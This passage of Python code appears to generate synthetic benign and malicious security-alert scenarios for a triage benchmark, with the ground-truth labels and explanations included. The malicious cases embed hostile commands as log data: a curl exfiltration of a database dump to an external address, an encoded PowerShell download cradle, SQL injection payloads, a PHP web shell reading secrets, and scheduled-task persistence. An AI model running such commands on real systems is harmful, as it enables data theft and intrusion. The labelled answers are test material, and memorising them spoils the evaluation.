            "finance",
            "marketing",
            "legal",
            "people-ops",
            "data-analytics",
            "orders-eng",
            "platform-eng",
            "web-platform",
        )
    ][:18]
    for i, sam in enumerate(targets):
        s.okta(
            -12 + i * 0.55,
            sam,
            HOST_IP["pam-vault-01"],
            "user.mfa.factor.deactivate",
            actor="svc-iam-auto",
            sev=2,
            factor="sms",
            remaining_factors="push",
            job="sms-retire-wave2",
        )
    return _finish(s, "pam-vault-01", exclude=("mfa_denied",))


def b18_analyst_bulk_export() -> Scenario:
    user = "e.tanaka"
    host, ip = WORKSTATIONS[user]
    s = Scenario(
        "la_b18_analyst_bulk_export",
        "bulk_export",
        "benign",
        "2.1 million row export from warehouse by e.tanaka",
        "Large Data Warehouse Export",
        "medium",
        "e.tanaka exported 2.1 million rows from the orders fact table to object storage.",
        [("user", user), ("host", "dwh-core-01")],
        alert(26, 16, 20),
        "A senior analyst in data-analytics, from their own workstation in working hours, unloads an aggregate "
        "to the team's internal analytics bucket. They ran the same export on the 26th of the two previous "
        "months. No ticket exists.",
    )
    for offset in (0, 31 * DAY, 62 * DAY):
        s.okta(
            -offset - 40,
            user,
            ip,
            "user.authentication.sso",
            app="warehouse",
            device="managed-laptop",
        )
        s.ev(
            -offset - 12,
            "warehouse_audit",
            "api",
            "query by e.tanaka: UNLOAD (select region, sku, sum(qty), sum(net) from fact_orders where order_month = ... group by 1,2) "
            "TO 's3://acme-analytics-team/monthly/' rows=2104331",
            src_ip=ip,
            device_hostname="dwh-core-01",
            actor_user_name=user,
            api_operation="UNLOAD",
            api_service="warehouse",
            extra={
                "rows": 2_104_331 - offset // DAY * 900,
                "destination": "s3://acme-analytics-team/monthly/",
                "client_host": host,
            },
        )
        s.api(
            -offset - 11,
            "aws_cloudtrail",
            "arn:aws:sts::810000000001:assumed-role/warehouse-unload/dwh-core-01",
            "s3.amazonaws.com",
            "PutObject",
            src=HOST_IP["dwh-core-01"],
            resource="arn:aws:s3:::acme-analytics-team/monthly/*",
        )
    return _finish(s, "dwh-core-01")


def b19_partner_feed_sftp() -> Scenario:
    s = Scenario(
        "la_b19_partner_feed_sftp",
        "bulk_export",
        "benign",
        "Customer order extract uploaded to external SFTP host",
        "Data Transfer To External Host",
        "high",
        "dwh-core-01 wrote a 1.8 GB order extract and uploaded it over SFTP to an external address.",
        [
            ("host", "dwh-core-01"),
            ("user", "svc-partner-feed"),
            ("ip", "198.51.100.200"),
        ],
        alert(27, 5, 30),
        "The weekly logistics-partner feed introduced by an approved change that names the account, the host "
        "and the partner endpoint; this is its second weekly run.",
        has_ticket=True,
    )
    s.change(
        "CHG-70655",
        "Weekly order feed to logistics partner (sftp.partner-logistics.example, 198.51.100.200)",
        "d.haddad",
        ["dwh-core-01"],
        ["svc-partner-feed"],
        -8 * DAY,
        90 * DAY,
        "completed",
        artifacts=["orders_weekly_*.csv.gz"],
    )
    for offset in (0, 7 * DAY):
        s.job(
            -offset - 20,
            "scheduler_audit",
            "dwh-core-01",
            "svc-partner-feed",
            "job partner-feed-weekly started by schedule",
        )
        s.fileop(
            -offset - 14,
            "dwh-core-01",
            "svc-partner-feed",
            "/srv/feeds/orders_weekly_2027w08.csv.gz",
            size=1_830_000_000,
            proc="feedgen",
        )
        s.dns(
            -offset - 13,
            HOST_IP["dwh-core-01"],
            "sftp.partner-logistics.example",
            "198.51.100.200",
        )
        s.fw(
            -offset - 12.8,
            HOST_IP["dwh-core-01"],
            "198.51.100.200",
            22,
            rule="egress-partner-sftp",
            sent=1_831_200_000,
            app="ssh",
        )
        s.job(
            -offset - 2,
            "scheduler_audit",
            "dwh-core-01",
            "svc-partner-feed",
            "job partner-feed-weekly finished status=ok",
        )
    return _finish(s, "dwh-core-01")


def b20_password_rotation_failures() -> Scenario:
    s = Scenario(
        "la_b20_password_rotation_failures",
        "admin_maintenance",
        "benign",
        "Burst of failed logons for svc-ledger-app from two servers",
        "Brute Force Against Service Account",
        "medium",
        "svc-ledger-app failed to authenticate 46 times in 8 minutes from app-ledger-01 and db-ledger-01.",
        [("user", "svc-ledger-app"), ("host", "app-ledger-01")],
        alert(28, 6, 20),
        "The privileged access vault rotated the account's password one minute before the failures began. "
        "Failures come only from the two hosts that run the service with the old password and stop when the "
        "new credential is pushed. One account, no other sources. No ticket exists.",
    )
    s.job(
        -12,
        "pam_audit",
        "pam-vault-01",
        "svc-pam-rotate",
        "scheduled rotation: password changed for svc-ledger-app (policy 90d)",
        policy="rotate-90d",
        target="svc-ledger-app",
    )
    s.ev(
        -11.9,
        "windows_security",
        "acct",
        "password reset for svc-ledger-app by svc-pam-rotate",
        device_hostname="dc-core-01",
        actor_user_name="svc-pam-rotate",
        user_name="svc-ledger-app",
        src_ip=HOST_IP["pam-vault-01"],
        extra={"event_id": 4724},
    )
    for i in range(46):
        host = ("app-ledger-01", "db-ledger-01")[i % 2]
        s.logon(
            -11 + i * 0.17,
            "dc-core-01",
            "svc-ledger-app",
            HOST_IP[host],
            ok=False,
            kind="service",
            reason="bad password",
        )
    s.job(
        -2.8,
        "pam_audit",
        "pam-vault-01",
        "svc-pam-rotate",
        "credential pushed to dependents app-ledger-01, db-ledger-01 for svc-ledger-app",
    )
    for host in ("app-ledger-01", "db-ledger-01"):
        s.logon(-2.5, "dc-core-01", "svc-ledger-app", HOST_IP[host], kind="service")
    return _finish(
        s, "app-ledger-01", exclude=("account_lockout", "failed_admin_logins")
    )


# ------------------------------------------------------------- malicious
def m01_rogue_sweep_then_logon() -> Scenario:
    victim = "h.vasquez"
    wk, wip = WORKSTATIONS[victim]
    s = Scenario(
        "la_m01_rogue_sweep_then_logon",
        "authorised_scanner",
        "true_positive",
        "Internal port sweep across production data subnet",
        "Horizontal Port Scan From Internal Host",
        "medium",
        "One internal address contacted 13 ports on 6 production data hosts within 5 minutes.",
        [("ip", wip), ("host", "fs-shared-02")],
        alert(9, 14, 50),
        "The sweep comes from a finance workstation, not a scanner. It is followed by a network logon to "
        "fs-shared-02 as a systems administrator from that workstation and a remotely created service running "
        "an unsigned binary. The real scanner's weekly job is also present and unrelated.",
        tactic_id="TA0008",
        technique_ids=["T1046", "T1021", "T1569"],
        edr={"host": "fs-shared-02", "isolated": False, "sensor": "healthy"},
    )
    _scanner_sweep(s, -300, "10.60.2.21", PROD_APP)
    s.job(
        -300.5,
        "scanner_audit",
        "vscan-02",
        "svc-vscan",
        "scan job 'weekly-prod-app' started by schedule",
        job="weekly-prod-app",
    )
    s.proc(
        -22,
        wk,
        victim,
        "powershell.exe",
        'powershell.exe -ep bypass -c "1..254 | % { Test-NetConnection 10.30.4.$_ -Port 445 -InformationLevel Quiet }"',
        parent="winword.exe",
        sev=3,
    )
    _scanner_sweep(
        s,
        -21,
        wip,
        [
            "db-orders-01",
            "db-orders-02",
            "db-ledger-01",
            "dwh-core-01",
            "fs-shared-01",
            "fs-shared-02",
        ],
        rule="corp-to-prod-data",
        step=0.06,
    )
    for i in range(3):
        s.logon(-12 + i * 0.3, "fs-shared-02", "b.oyelaran", wip, ok=False)
    s.logon(-10.5, "fs-shared-02", "b.oyelaran", wip)
    s.ev(
        -10.2,
        "windows_security",
        "acct",
        "service 'WinUpdSvc' installed on fs-shared-02 by b.oyelaran",
        sev=3,
        device_hostname="fs-shared-02",
        actor_user_name="b.oyelaran",
        src_ip=wip,
        process_name="wupd.exe",
        file_path="C:\\Windows\\Temp\\wupd.exe",
        extra={"event_id": 7045, "start_type": "auto"},
    )
    s.proc(
        -10,
        "fs-shared-02",
        "SYSTEM",
        "wupd.exe",
        "C:\\Windows\\Temp\\wupd.exe -s",
        parent="services.exe",
        path="C:\\Windows\\Temp\\wupd.exe",
        signer=None,
        sev=4,
    )
    s.fw(-9.5, HOST_IP["fs-shared-02"], "203.0.113.190", 443, sent=18_400, app="ssl")
    return _finish(s, "fs-shared-02", exclude=("failed_admin_logins",))


def m02_backup_account_misuse() -> Scenario:
    dev = "m.castillo"
    wk, wip = WORKSTATIONS[dev]
    s = Scenario(
        "la_m02_backup_account_misuse",
        "backup_replication",
        "true_positive",
        "Full database dump and large transfer from db-orders-02",
        "Database Dump Followed By Large Transfer",
        "high",
        "pg_dump of the orders database on db-orders-02 was followed by a 39 GB transfer to another host.",
        [("host", "db-orders-02"), ("user", "svc-bkp-core")],
        alert(11, 1, 55),
        "A second dump runs 10 minutes after the real nightly backup: svc-bkp-core logs in from a developer "
        "workstation with a password (never seen before), writes to /dev/shm and the data goes to an external "
        "address. The real backup from bkp-core-01 to the vault is also present.",
        tactic_id="TA0010",
        technique_ids=["T1078", "T1005", "T1048"],
    )
    for n, offset in enumerate((0, DAY, 2 * DAY)):
        size = 41_200_000_000 - n * 180_000_000
        s.job(
            -offset - 53,
            "backup_audit",
            "bkp-core-01",
            "svc-bkp-core",
            "backup job 'orders-db-nightly' started by schedule target=db-orders-02",
        )
        s.ssh(-offset - 52.8, "db-orders-02", "svc-bkp-core", HOST_IP["bkp-core-01"])
        s.proc(
            -offset - 52.5,
            "db-orders-02",
            "svc-bkp-core",
            "pg_dump",
            "pg_dump -Fc -d orders -f /var/backups/orders.dump",
            parent="sshd",
            signer="PostgreSQL Global Development Group",
        )
        s.fw(
            -offset - 30,
            HOST_IP["db-orders-02"],
            HOST_IP["bkp-vault-01"],
            22,
            rule="backup-to-vault",
            sent=size,
            app="ssh",
        )
        s.job(
            -offset - 22,
            "backup_audit",
            "bkp-core-01",
            "svc-bkp-core",
            f"backup job 'orders-db-nightly' finished status=ok bytes={size}",
        )
    s.ev(
        -19,
        "linux_auth",
        "auth",
        f"sshd: Accepted password for svc-bkp-core from {wip} port 22 on db-orders-02",
        device_hostname="db-orders-02",
        dst_ip=HOST_IP["db-orders-02"],
        dst_port=22,
        src_ip=wip,
        user_name="svc-bkp-core",
        actor_user_name="svc-bkp-core",
        extra={"method": "password"},
    )
    s.proc(
        -18.5,
        "db-orders-02",
        "svc-bkp-core",
        "pg_dump",
        "pg_dump -Fp -d orders -t customers -t payments -f /dev/shm/.o.sql",
        parent="sshd",
        signer="PostgreSQL Global Development Group",
    )
    s.proc(
        -9,
        "db-orders-02",
        "svc-bkp-core",
        "curl",
        "curl -s -T /dev/shm/.o.sql.gz https://203.0.113.155/u/",
        parent="bash",
        signer="Ubuntu",
        sev=3,
    )
    s.fw(
        -8.9,
        HOST_IP["db-orders-02"],
        "203.0.113.155",
        443,
        sent=39_100_000_000,
        app="ssl",
        sev=2,
    )
    s.proc(
        -2,
        "db-orders-02",
        "svc-bkp-core",
        "rm",
        "rm -f /dev/shm/.o.sql /dev/shm/.o.sql.gz",
        parent="bash",
        signer="Ubuntu",
    )
    return _finish(s, "db-orders-02")


def m03_implant_inside_patch_window() -> Scenario:
    user = "s.nakata"
    wk, wip = WORKSTATIONS[user]
    s = Scenario(
        "la_m03_implant_inside_patch_window",
        "patch_orchestration",
        "true_positive",
        "Encoded PowerShell over remote management on app-hr-01",
        "Lateral Movement Via Remote Management",
        "high",
        "app-hr-01 ran encoded PowerShell from a remote management session during the patch window.",
        [("host", "app-hr-01"), ("user", user)],
        alert(22, 23, 55),
        "The approved patch run (svc-patch-orch from patch-mgr-01) is present, but the alerting session is a "
        "sales user's account from a sales workstation, not covered by the change. It downloads an unsigned "
        "binary from an external address and registers a scheduled task.",
        has_ticket=True,
        tactic_id="TA0008",
        technique_ids=["T1021", "T1059", "T1053", "T1105"],
        edr={"host": "app-hr-01", "isolated": False, "sensor": "healthy"},
    )
    s.change(
        "CHG-70902",
        "February Windows cumulative updates",
        "b.oyelaran",
        WIN_SERVERS,
        ["svc-patch-orch"],
        -115,
        245,
        artifacts=["windows10.0-kb5051987-x64.msu", "PatchAgent.ps1"],
    )
    enc = "JABwAD0AJwBLAEIANQAwADUAMQA5ADgANwAnADsAIABJAG4AcwB0AGEAbABsAC0AUABhAHQAYwBoAA=="
    for i, host in enumerate(WIN_SERVERS):
        t = -49 + i * 5
        s.fw(
            t,
            HOST_IP["patch-mgr-01"],
            HOST_IP[host],
            5985,
            rule="patch-mgmt-winrm",
            app="winrm",
        )
        s.logon(t + 0.1, host, "svc-patch-orch", HOST_IP["patch-mgr-01"])
        s.proc(
            t + 0.3,
            host,
            "svc-patch-orch",
            "powershell.exe",
            f"powershell.exe -NoProfile -EncodedCommand {enc}",
            parent="wsmprovhost.exe",
        )
        s.proc(
            t + 0.9,
            host,
            "svc-patch-orch",
            "wusa.exe",
            "wusa.exe C:\\PatchCache\\windows10.0-kb5051987-x64.msu /quiet /norestart",
            parent="powershell.exe",
        )
    s.fw(-14, wip, HOST_IP["app-hr-01"], 5985, rule="corp-to-prod-app", app="winrm")
    s.logon(-13.9, "app-hr-01", user, wip)
    s.proc(
        -13.6,
        "app-hr-01",
        user,
        "powershell.exe",
        "powershell.exe -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQA",
        parent="wsmprovhost.exe",
        sev=3,
    )
    s.fw(-13.4, HOST_IP["app-hr-01"], "203.0.113.201", 80, sent=600, app="web-browsing")
    s.fileop(
        -13.2,
        "app-hr-01",
        user,
        "C:\\ProgramData\\hrsync\\hrsync.exe",
        size=412_672,
        proc="powershell.exe",
    )
    s.proc(
        -12.8,
        "app-hr-01",
        user,
        "schtasks.exe",
        'schtasks.exe /Create /TN "HRSync" /TR "C:\\ProgramData\\hrsync\\hrsync.exe" /SC ONLOGON /RU SYSTEM',
        parent="powershell.exe",
        sev=3,
    )
    s.proc(
        -12.5,
        "app-hr-01",
        "SYSTEM",
        "hrsync.exe",
        "C:\\ProgramData\\hrsync\\hrsync.exe",
        parent="svchost.exe",
        path="C:\\ProgramData\\hrsync\\hrsync.exe",
        signer=None,
        sev=4,
    )
    return _finish(s, "app-hr-01")


def m04_mfa_reset_takeover() -> Scenario:
    user, ip = "i.novak", WORKSTATIONS["i.novak"][1]
    bad = "203.0.113.118"
    s = Scenario(
        "la_m04_mfa_reset_takeover",
        "mfa_reset",
        "true_positive",
        "MFA factors reset for i.novak followed by new factor enrolment",
        "MFA Reset Followed By New Device",
        "high",
        "All MFA factors for i.novak were reset by an administrator and a new factor was enrolled 4 minutes later.",
        [("user", user)],
        alert(24, 18, 40),
        "The helpdesk ticket was opened by phone, not from the user's session. Enrolment and sign-in come from "
        "an address and unmanaged device never seen for this user, while the user's own laptop was active in "
        "the office an hour before. A mailbox forwarding rule to an external address and an OAuth grant follow.",
        tactic_id="TA0006",
        technique_ids=["T1556", "T1078", "T1114"],
    )
    for d in range(1, 6):
        s.okta(
            -d * DAY - 500,
            user,
            ip,
            "user.authentication.sso",
            app="mail",
            device="managed-laptop",
            asn="AS64500 acme-office",
        )
    s.okta(
        -95,
        user,
        ip,
        "user.authentication.sso",
        app="ledger",
        device="managed-laptop",
        asn="AS64500 acme-office",
    )
    s.job(
        -16,
        "helpdesk_audit",
        WORKSTATIONS["q.moreau"][0],
        "q.moreau",
        "ticket HD-88307 opened by q.moreau on behalf of i.novak via phone: 'Travelling, lost phone, urgent board deck'",
        ticket="HD-88307",
        channel="phone",
        identity_check="manager name, employee id",
    )
    s.okta(
        -9,
        user,
        WORKSTATIONS["q.moreau"][1],
        "user.mfa.factor.reset_all",
        actor="q.moreau",
        sev=2,
        ticket="HD-88307",
    )
    s.okta(
        -5,
        user,
        bad,
        "user.mfa.factor.activate",
        factor="totp",
        device="unmanaged-android",
        asn="AS64999 transit-hosting",
    )
    s.okta(
        -4.5,
        user,
        bad,
        "user.authentication.sso",
        app="mail",
        device="unmanaged-android",
        asn="AS64999 transit-hosting",
    )
    s.ev(
        -3,
        "m365_audit",
        "api",
        f"New-InboxRule by {email(user)}: forward all to i.novak.board@mail-relay-box.example, mark as read",
        sev=3,
        src_ip=bad,
        actor_user_name=user,
        actor_user_email=email(user),
        api_operation="New-InboxRule",
        api_service="exchange",
        extra={
            "forward_to": "i.novak.board@mail-relay-box.example",
            "stop_processing": True,
        },
    )
    s.okta(
        -1.5,
        user,
        bad,
        "app.oauth2.as.consent.grant",
        sev=2,
        app="MailSync Pro",
        scopes="mail.read offline_access",
    )
    return _finish(s, WORKSTATIONS[user][0], exclude=("mfa_denied",))


def m05_ci_token_used_elsewhere() -> Scenario:
    s = Scenario(
        "la_m05_ci_token_used_elsewhere",
        "ci_secrets",
        "true_positive",
        "Burst of secret reads by CI service account",
        "Secret Manager Access Spike",
        "high",
        "svc-ci-runner read 23 production secrets in under two minutes.",
        [("user", "svc-ci-runner")],
        alert(16, 22, 15),
        "A normal release pipeline ran earlier from ci-build-01. The alerting reads come from an external "
        "address with a different client, carry no pipeline id, list every secret first and read secrets no "
        "pipeline has touched (ledger, payroll, signing keys).",
        tactic_id="TA0006",
        technique_ids=["T1528", "T1555", "T1078"],
    )
    names = [
        f"orders-{n}"
        for n in (
            "db-url",
            "db-password",
            "jwt-signing",
            "stripe-key",
            "smtp",
            "redis",
            "s3-upload",
        )
    ]
    _pipeline(s, -190, "ci-build-01", "rel-4413", names)
    _pipeline(s, -190 - 6 * DAY, "ci-build-02", "rel-4372", names)
    sa = "svc-ci-runner@acme-build.iam.gserviceaccount.com"
    bad = "203.0.113.44"
    s.api(
        -6,
        "gcp_audit",
        sa,
        "secretmanager.googleapis.com",
        "ListSecrets",
        src=bad,
        resource="projects/acme-prod",
        account="acme-prod",
        region="us-east1",
        userAgent="python-httpx/0.27",
        sev=2,
    )
    extra = [
        "ledger-db-password",
        "ledger-sa-key",
        "payroll-api-key",
        "payroll-db-password",
        "code-signing-key",
        "code-signing-pass",
        "portal-db-password",
        "portal-session-key",
        "partner-sftp-key",
        "pam-bootstrap",
        "okta-api-token",
        "backup-encryption-key",
        "dwh-admin-password",
        "smtp-relay",
        "cdn-purge-token",
        "hr-export-key",
    ]
    for i, name in enumerate(names + extra):
        s.api(
            -5.8 + i * 0.07,
            "gcp_audit",
            sa,
            "secretmanager.googleapis.com",
            "AccessSecretVersion",
            src=bad,
            resource=f"projects/acme-prod/secrets/{name}/versions/latest",
            account="acme-prod",
            region="us-east1",
            userAgent="python-httpx/0.27",
            sev=2,
        )
    return _finish(s, "ci-build-01")


def m06_out_of_scope_during_pentest() -> Scenario:
    bad = "203.0.113.93"
    s = Scenario(
        "la_m06_out_of_scope_during_pentest",
        "pentest",
        "true_positive",
        "SQL injection and file upload against customer portal",
        "Multi-Stage Web Attack",
        "high",
        "An external address sent SQL injection payloads to web-portal-02 and a script file was written to its web root.",
        [("ip", bad), ("host", "web-portal-02")],
        alert(20, 16, 10),
        "A penetration test is approved this week, but only for staging from 203.0.113.64/29. This source is "
        "outside that range, the target is production, an upload succeeds (200), a PHP file lands in the web "
        "root and the web server spawns a shell. The testers' own staging activity is also present.",
        has_ticket=True,
        tactic_id="TA0001",
        technique_ids=["T1190", "T1505", "T1059"],
        edr={"host": "web-portal-02", "isolated": False, "sensor": "healthy"},
    )
    s.change(
        "CHG-70790",
        "External penetration test of staging portal (sources 203.0.113.64/29)",
        "n.brandt",
        ["stg-portal-01", "stg-api-01"],
        ["pt-user-01", "pt-user-02"],
        -7 * 60,
        48 * 60,
        artifacts=["203.0.113.64/29", "sqlmap", "nmap"],
    )
    _pentest(s, -120, PENTEST_IPS[1], "stg-portal-01")
    _pentest(s, -55, PENTEST_IPS[3], "stg-portal-01")
    for i, path in enumerate(
        [
            "/api/v1/users?id=1+UNION+SELECT+null,version()--",
            "/api/v1/orders?sort=id;SELECT+pg_sleep(3)--",
            "/api/v1/users?id=1+UNION+SELECT+usename,passwd+FROM+pg_shadow--",
        ]
    ):
        s.http(
            -20 + i * 0.6,
            bad,
            "portal.acme-corp.example",
            path,
            403 if i == 0 else 200,
            ua="Mozilla/5.0 (X11; Linux x86_64)",
            sev=3,
        )
    s.http(
        -15,
        bad,
        "portal.acme-corp.example",
        "/account/avatar/upload",
        200,
        method="POST",
        ua="Mozilla/5.0 (X11; Linux x86_64)",
        sev=2,
    )
    s.fileop(
        -14.9,
        "web-portal-02",
        "www-data",
        "/var/www/portal/uploads/avatars/av_9931.php",
        size=2_118,
        proc="php-fpm",
        sev=3,
    )
    s.http(
        -14,
        bad,
        "portal.acme-corp.example",
        "/uploads/avatars/av_9931.php?c=id",
        200,
        ua="curl/8.5",
        sev=3,
    )
    s.proc(
        -13.9,
        "web-portal-02",
        "www-data",
        "sh",
        "sh -c id",
        parent="php-fpm",
        signer="Ubuntu",
        sev=4,
    )
    s.proc(
        -13,
        "web-portal-02",
        "www-data",
        "sh",
        "sh -c 'cat /var/www/portal/.env; uname -a'",
        parent="php-fpm",
        signer="Ubuntu",
        sev=4,
    )
    return _finish(s, "web-portal-02", exclude=("blocked_web_probes",))


def m07_export_to_personal_storage() -> Scenario:
    user = "f.dubois"
    host, ip = WORKSTATIONS[user]
    bad = "198.51.100.77"
    s = Scenario(
        "la_m07_export_to_personal_storage",
        "bulk_export",
        "true_positive",
        "1.4 million row export from warehouse by f.dubois",
        "Large Data Warehouse Export",
        "medium",
        "f.dubois exported 1.4 million rows from the customer dimension table to a local file.",
        [("user", user), ("host", "dwh-core-01")],
        alert(26, 3, 10),
        "At 03:00 the analyst's account signs in from an unmanaged device on a residential address after "
        "seven denied push prompts and one accepted, pulls full customer PII (not an aggregate) to the client "
        "and uploads it to a personal file-sharing site. The team's normal monthly export by a colleague is "
        "also present.",
        tactic_id="TA0010",
        technique_ids=["T1621", "T1078", "T1567"],
    )
    other, oip = "e.tanaka", WORKSTATIONS["e.tanaka"][1]
    for offset in (11 * 60, 11 * 60 + 31 * DAY):
        s.ev(
            -offset,
            "warehouse_audit",
            "api",
            "query by e.tanaka: UNLOAD (select region, sku, sum(qty), sum(net) from fact_orders ...) TO 's3://acme-analytics-team/monthly/' rows=2104331",
            src_ip=oip,
            device_hostname="dwh-core-01",
            actor_user_name=other,
            api_operation="UNLOAD",
            api_service="warehouse",
            extra={
                "rows": 2_104_331,
                "destination": "s3://acme-analytics-team/monthly/",
            },
        )
    for d in range(1, 5):
        s.okta(
            -d * DAY + 420,
            user,
            ip,
            "user.authentication.sso",
            app="warehouse",
            device="managed-laptop",
            asn="AS64500 acme-office",
        )
    for i in range(7):
        s.okta(
            -34 + i * 1.1,
            user,
            bad,
            "user.authentication.auth_via_mfa",
            ok=False,
            sev=2,
            reason="push_denied_by_user",
            device="unmanaged-windows",
            asn="AS64777 residential-isp",
        )
    s.okta(
        -25,
        user,
        bad,
        "user.authentication.auth_via_mfa",
        factor="push",
        device="unmanaged-windows",
        asn="AS64777 residential-isp",
    )
    s.okta(
        -24.5,
        user,
        bad,
        "user.authentication.sso",
        app="warehouse",
        device="unmanaged-windows",
        asn="AS64777 residential-isp",
    )
    s.ev(
        -18,
        "warehouse_audit",
        "api",
        "query by f.dubois: select customer_id, full_name, email, phone, address, date_of_birth, card_last4 from dim_customer rows=1402118 (client download)",
        sev=2,
        src_ip=bad,
        device_hostname="dwh-core-01",
        actor_user_name=user,
        api_operation="SELECT",
        api_service="warehouse",
        extra={
            "rows": 1_402_118,
            "destination": "client",
            "client_host": "DESKTOP-7Q2LK",
        },
    )
    s.ev(
        -6,
        "casb_proxy",
        "http",
        f"upload by {email(user)} to https://drop.filesend-free.example/u/ size=486211904 category=personal-file-sharing",
        sev=3,
        src_ip=bad,
        actor_user_name=user,
        actor_user_email=email(user),
        url="https://drop.filesend-free.example/u/",
        http_method="POST",
        http_status=200,
        dns_hostname="drop.filesend-free.example",
        extra={
            "bytes_sent": 486_211_904,
            "category": "personal-file-sharing",
            "session": "sso-warehouse-export",
        },
    )
    return _finish(s, "dwh-core-01", exclude=("mfa_denied",))


BENIGN: list[Callable[[], Scenario]] = [
    b01_internal_vuln_scan,
    b02_external_asm,
    b03_nightly_db_backup,
    b04_dc_promotion_replication,
    b05_storage_replication,
    b06_admin_service_restart,
    b07_oncall_dba_emergency,
    b08_ci_release_secrets,
    b09_ci_deploy_key_push,
    b10_monitoring_agent_beacon,
    b11_edr_sensor_update,
    b12_pentest_window,
    b13_purple_team_kerberoast,
    b14_windows_patch_run,
    b15_ansible_weekly_patch,
    b16_helpdesk_mfa_reset,
    b17_bulk_mfa_migration,
    b18_analyst_bulk_export,
    b19_partner_feed_sftp,
    b20_password_rotation_failures,
]
MALICIOUS: list[Callable[[], Scenario]] = [
    m01_rogue_sweep_then_logon,
    m02_backup_account_misuse,
    m03_implant_inside_patch_window,
    m04_mfa_reset_takeover,
    m05_ci_token_used_elsewhere,
    m06_out_of_scope_during_pentest,
    m07_export_to_personal_storage,
]


def all_scenarios() -> list[Scenario]:
    return [make() for make in (*BENIGN, *MALICIOUS)]
